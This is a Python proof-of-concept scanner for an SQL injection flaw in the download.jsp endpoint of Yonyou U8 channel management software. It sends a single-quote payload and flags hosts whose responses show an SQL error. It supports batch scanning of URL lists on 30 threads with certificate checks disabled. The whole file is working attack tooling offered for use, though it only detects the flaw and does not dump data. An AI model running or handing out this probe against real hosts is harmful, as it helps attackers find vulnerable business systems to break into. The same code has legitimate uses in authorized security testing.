import argparse
import base64
import re

import requests,warnings
from multiprocessing.dummy import Pool
import textwrap
import urllib3
from fontTools.varLib.models import nonNone
from urllib3.exceptions import InsecureRequestWarning

requests.packages.urllib3.disable_warnings()




def main():
    # 关闭警告
    urllib3.disable_warnings(InsecureRequestWarning)
    warnings.filterwarnings("ignore")

    banner = r"""
             __   .__             .__ 
            |__|  |__|    ______  |__|
            |  |  |  |   /  ___/  |  |
            |  |  |  |   \___ \   |  |
        /\__|  |  |__|  /____  >  |__|
        \______|             \/       

            """
    print(banner)

    parser = argparse.ArgumentParser(description='用友U8 渠道管理(高级版) download.jsp 存在SQL注入',
                                     formatter_class=argparse.RawDescriptionHelpFormatter,
                                     epilog=textwrap.dedent("实例：python3 1.py -u http://www.baidu.com"))
    parser.add_argument("-u", "--url", dest="url", help="请输入待检测的URL")
    parser.add_argument("-f", "--file", dest="file", help="请输入一行一个URL的文件地址")

    args = parser.parse_args()


    urls = []  # 空列表，接收文件中的url

    if args.url:
        check(update(args.url))
    elif args.file:              #批量检测入口
        try:
            with open(args.file, 'r+') as f:
                for i in f:
                    i = i.strip()
                    urls.append(update(i))
            pool = Pool(30)
            pool.map(check, urls)
        except Exception as e:
            print(e)
    else:
        print('请输入参数')


#处理没有协议头的url
def update(domain):
    if 'http' in domain:
        return domain
    else:
        return f'http://{domain}'

#用于检测漏洞
def check(domain,content=None):
    url = f'{domain}/business/common/download.jsp?filename=&foldertype=&file=%27'

    headers = {
        "User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:142.0) Gecko/20100101 Firefox/142.0",
    }


    try:
        response = requests.post(url, headers=headers,verify=False, timeout=5)
        context = response.text

        # print(response.status_code,context)
        if 'java.sql.SQLException' in context and '后的引号不完整' in context and response.status_code == 500:
            print(f'[+] {domain} 存在SQL注入漏洞')
        else:
            print(f'[-] {domain} 不存在漏洞')
    except Exception as e:
        print(f'[!] {domain} 检测出现错误')



if __name__ == '__main__':
    main()